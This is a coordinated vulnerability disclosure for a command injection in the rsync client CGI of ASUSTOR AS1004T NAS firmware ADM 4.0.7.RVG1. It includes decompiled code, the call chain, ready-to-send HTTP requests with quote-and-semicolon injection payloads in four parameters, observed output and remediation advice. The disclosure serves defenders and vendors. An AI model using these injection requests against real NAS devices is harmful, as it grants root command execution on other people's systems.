# [CVE-TBD] ASUSTOR AS1004T ADM 4.0.7.RVG1 Rsync Client Command Injection (CWE-78)

## VulDB Submission Fields

- Vendor: ASUSTOR
- Product: AS1004T
- Version or Commit: ADM 4.0.7.RVG1
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
A command injection vulnerability was discovered in ASUSTOR AS1004T firmware ADM 4.0.7.RVG1. The Rsync Client handler /portal/apis/backupRestore/rsyncclient.cgi requires an administrator session and, in its get_module_folders action, takes the server_ip, rsync_user, server_port and module_path request parameters and inserts them into the shell command /usr/builtin/bin/rsync --password-file=<tmpfile> "rsync://<user>@<host>:<port>/<module>" > <log> 2> <log>, which is executed through As_System (system("/bin/sh -c ...")). The values are placed inside the double-quoted rsync URL without escaping, and As_System only rejects the backtick and dollar characters, so a double quote in server_ip, server_port, rsync_user or module_path closes the quote and a semicolon chains an arbitrary command. Reproduction: log in as an administrator, then POST act=get_module_folders&server_ip=192.0.2.10%22%3Becho%20PWNED%3E%2Ftmp%2Fasustor_rsync_poc%3B%22&server_port=873&rsync_user=u&rsync_passwd=p&module_path=m&task_name=t with the session id in the query string; the root CGI process executes the injected echo and creates /tmp/asustor_rsync_poc containing PWNED. The same works through server_port, rsync_user and module_path, while a non-administrator session is rejected with error 5000. The issue is a different weakness (CWE-78) from CVE-2026-18188 (CWE-134 format string in Rsync Backup, versions 4.1.0 and later) and gives an ADM administrator arbitrary root command execution. Proposed CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H (7.2).
```

---

## Technical Disclosure

### Summary

The backup feature exposes an rsync client CGI. Its `get_module_folders`
action accepts connection parameters from the request and builds an rsync
command line that embeds those parameters inside a double-quoted
`rsync://user@host:port/module` URL. The command is executed with
`As_System()`, i.e. `system("/bin/sh -c ...")`, and the only characters that
helper rejects are the backtick and the dollar sign. A double quote therefore
terminates the quoted URL and a semicolon starts a new command, which the CGI
runs with the privileges of the web server process (root).

### Affected Product

- Vendor: ASUSTOR
- Product: AS1004T (4-bay ARM NAS, Marvell Armada 370)
- Firmware: ADM **4.0.7.RVG1** (build 2024-07-16), image `ARM_4.0.7.RVG1.img`,
  SHA-256 `20f3fcd0090bb50d472105add1a432ede95a5dbcdcb8c63d32089a4668b60b85`
- Components: `/usr/builtin/webman/portal/apis/backupRestore/rsyncclient.cgi`
  and `libservice.so.0.0::Rsync_Get_Module_File_List`
- Web front end: lighttpd 1.4.58, TCP/8000 HTTP and TCP/8001 HTTPS
- Affected versions: 4.0.7.RVG1 is verified. Later ADM builds were not tested.

### Vulnerability Details and Root Cause

`rsyncclient.cgi` requires an administrator session. The `get_module_folders`
handler reads the connection parameters without validating or escaping them:

```c
/* rsyncclient.cgi, get_module_folders */
if ( !Get_Param(agent, "server_ip") ) ...
if ( !Get_Param(agent, "server_port") ) ...
if ( !Get_Param(agent, "rsync_user") ) ...
if ( !Get_Param(agent, "rsync_passwd") ) ...
module_path = Get_Param(agent, "module_path");
...
if ( Rsync_Get_Module_File_List(host, port, user, password, module_path, ...) < 0 )
```

`Rsync_Get_Module_File_List` (`libservice.so.0.0`) builds and runs the command:

```c
sprintf(cmd,
  "/usr/builtin/bin/rsync --password-file=%s \"rsync://%s@%s:%s/%s\" > %s 2> %s",
  password_file, user, host, port, module, log1, log2);
As_System(cmd);          /* system("/bin/sh -c ...") */
```

`As_System` calls `Try_Escaping_Characters_To_Avoid_Command_Injection`, whose
deny-list contains only the backtick and the dollar sign; a double quote and a
semicolon pass through untouched. `host`, `user` and `module` are inserted
between the double quotes of the URL, so the payload

```
192.0.2.10";echo PWNED>/tmp/asustor_rsync_poc;"
```

produces the shell command

```
rsync ... "rsync://u@192.0.2.10";echo PWNED>/tmp/asustor_rsync_poc;":873/m" ...
```

and the injected `echo` runs as root.

### Vulnerable Component / Function / Call Chain

```
POST /portal/apis/backupRestore/rsyncclient.cgi?sid=<admin sid>
  O_CGI_AGENT::Revive_Session(agent)                 (administrator)
  main -> act=get_module_folders -> sub_15148
        -> Get_Param("server_ip"/"server_port"/"rsync_user"/"module_path")
        -> libservice::Rsync_Get_Module_File_List
             -> sprintf("rsync --password-file=... \"rsync://%s@%s:%s/%s\" ...")
             -> As_System -> system("/bin/sh -c ...")
```

### Authentication Requirements and Attack Conditions

- The attacker needs a valid ADM **administrator** session; a non-administrator
  session is rejected with `{"success": false, "error_code": 5000}`.
- Network access to the ADM HTTP/HTTPS port is required.
- The rsync binary and the normal backup feature do not need to work: the
  shell parses and executes the injected command even though rsync itself then
  fails to connect.
- The injected command runs as root, so an ADM administrator crosses the OS
  privilege boundary.

### Proof of Concept and Reproduction

The complete raw requests are in `poc-request.txt`.

1. Log in as an administrator and keep the session id.

2. Send the injection with the session id in the query string:

   ```
   POST /portal/apis/backupRestore/rsyncclient.cgi?sid=<sid> HTTP/1.1
   Content-Type: application/x-www-form-urlencoded

   act=get_module_folders&server_ip=192.0.2.10%22%3Becho%20PWNED%3E%2Ftmp%2Fasustor_rsync_poc%3B%22&server_port=873&rsync_user=u&rsync_passwd=p&module_path=m&task_name=t
   ```

3. Verify on the NAS that `/tmp/asustor_rsync_poc` exists and contains
   `PWNED`; it is created by the root CGI process. The response itself may be
   empty or an rsync connection error because the rsync client fails, but the
   injected command has already run.

4. Control: repeat the request with a non-administrator session; the CGI
   answers `5000` and the marker is not created.

### Observed Results and Evidence

```
# admin session, body as above
sh: /bin/chmod: not found
rsync: failed to connect to 192.0.2.10 (192.0.2.10): Connection refused (111)
rsync error: error in socket IO (code 10) at clientserver.c(256) [Receiver=3.1.3]
Content-type: text/plain; charset=utf-8

marker /tmp/asustor_rsync_poc: PWNED

# non-administrator session
{ "success": false, "error_code": 5000 }
marker: MISSING
```

The same test with the payload placed in each other URL component also
produced root-owned markers: `rsync_user` (`u";echo USER_OK>/tmp/ev_user;"` ->
`USER_OK`), `server_port` (`873";echo PORT>/tmp/regress_port;"` -> `PORT`) and
`module_path` (`m";echo MOD>/tmp/regress_mod;"` -> `MOD`). All four URL
components are therefore inserted unescaped and are dynamically confirmed
injection points.

### Security Impact

An ADM administrator obtains arbitrary command execution as root on the NAS.
The ADM administrator role is a web management role, not an OS-root shell, so
this breaks the privilege boundary between the management account and the
underlying operating system and allows persistent root compromise
(confidentiality, integrity and availability of the device and its data).

### CWE and CVSS Vector

- CWE-78: Improper Neutralization of Special Elements used in an OS Command
- CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H (7.2)

### Related CVEs / Novelty Analysis

- CVE-2026-18188 (ASUSTOR advisory 67) is a format string weakness (CWE-134)
  in the Rsync Backup feature affecting ADM 4.1.0 through 4.3.3.RUN1 and 5.0.0
  through 5.1.3.RI81; it is a different root cause (unsafe format strings in
  configuration/log processing) and does not cover 4.0.7.RVG1.
- The command construction reported here is an argument-quoting/command
  injection defect (CWE-78) in the rsync URL components; it gives root command
  execution rather than memory disclosure or DoS. No public report of this
  injection was found.
- Team finding AS1004T-F1 covers a different command injection in
  `cifsdrive.cgi`; AS1004T-F2 is a firewall.cgi stack overflow. Neither covers
  `rsyncclient.cgi`.

### Suggested Remediation

- Do not build shell command lines from request data. Execute rsync with
  `execve()`/`posix_spawn()` and an argument vector so no shell parses the
  values.
- If a shell is unavoidable, strictly validate `server_ip` (IP literal or
  hostname character set), `server_port` (digits), `rsync_user` and
  `module_path` (allow-list), and escape every component for the shell.
- Extend `As_System`'s escaping to cover quotes, whitespace, semicolons,
  pipes, redirections and newlines, and prefer never passing untrusted data
  through `system()`.
- Run the backup CGI under an unprivileged service account so a missing check
  cannot yield root.

### Disclosure Status

- Vendor notification: yes (coordinated by the team).
- CVE: not assigned (CVE-TBD).
- Public disclosure: this document is the initial technical disclosure.
